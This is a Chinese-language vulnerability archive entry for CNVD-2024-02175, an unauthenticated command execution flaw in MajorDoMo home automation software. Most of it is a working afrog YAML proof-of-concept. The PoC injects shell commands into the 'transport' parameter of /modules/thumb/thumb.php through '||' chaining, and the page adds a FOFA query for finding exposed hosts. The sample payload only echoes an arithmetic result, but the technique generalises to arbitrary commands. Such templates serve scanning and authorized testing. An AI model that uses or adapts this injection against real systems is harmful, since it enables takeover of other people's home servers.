---
title: 'CNVD-2024-02175: MajorDoMo rce'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MajorDoMo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2024/CNVD-2024-02175.yaml
biupoc_url: https://poc.biu.life/ti/CH39wbykEark5zHAAZoJgxRJnBXJWmCd5Jyi4HAIxWg3tG2YdjRswotBrz1lVvlcvu37akHj
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/MajorDoMo/MajorDoMo-thumb.php%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-02175).md
- https://cvepremium.circl.lu/vuln/cnvd-2024-02175
- https://www.cnblogs.com/luoluostudy/p/18187533
- https://cn-sec.com/archives/3846573.html
- https://xsx.tw/exploit/3642/
- https://cn-sec.com/archives/2664195.html
- https://lmboke.com/archives/cnvd-2024-02175
---

# CNVD-2024-02175: MajorDoMo rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CH39wbykEark5zHAAZoJgxRJnBXJWmCd5Jyi4HAIxWg3tG2YdjRswotBrz1lVvlcvu37akHj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MajorDoMo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MajorDoMo 是一款用于家庭自动化和控制的开源软件,它允许您使用各种设备和协议控制您的家庭设备,该应用存在命令执行漏洞，可获取系统权限。fofa: app="MajordomoSL"

## PoC

```yaml
id: CNVD-2024-02175
info:
  name: MajorDoMo rce
  author: laohuan12138
  severity: critical
  verified: true
  description: |-
    MajorDoMo 是一款用于家庭自动化和控制的开源软件,它允许您使用各种设备和协议控制您的家庭设备,该应用存在命令执行漏洞，可获取系统权限。
    fofa: app="MajordomoSL"
  references:
    - https://mp.weixin.qq.com/s/2K3QrdFrJRmP29JgpTEKQg
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: rce,cnvd,cnvd2024
  created: 2024/05/13

set:
  num1: randomInt(1000,9999)
  num2: randomInt(1000,9999)

rules:
  r0:
    request:
      method: GET
      path: /modules/thumb/thumb.php?url=cnRzcDovL2EK&debug=1&transport=%7C%7C+%28echo+%27%5BS%5D%27%3B+expr+{{num1}}+\*+{{num2}}%3B+echo+%27%5BE%5D%27%29%23%3B
    expression: response.status == 200 && response.body.bcontains(bytes(string(num1 * num2)))

expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2024-02175-majordomo-rce.yaml`](../../pocs/2025/2025_cnvd-2024-02175-majordomo-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2024/CNVD-2024-02175.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/MajorDoMo/MajorDoMo-thumb.php%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-02175).md
- https://cvepremium.circl.lu/vuln/cnvd-2024-02175
- https://www.cnblogs.com/luoluostudy/p/18187533
- https://cn-sec.com/archives/3846573.html
- https://xsx.tw/exploit/3642/
- https://cn-sec.com/archives/2664195.html
- https://lmboke.com/archives/cnvd-2024-02175
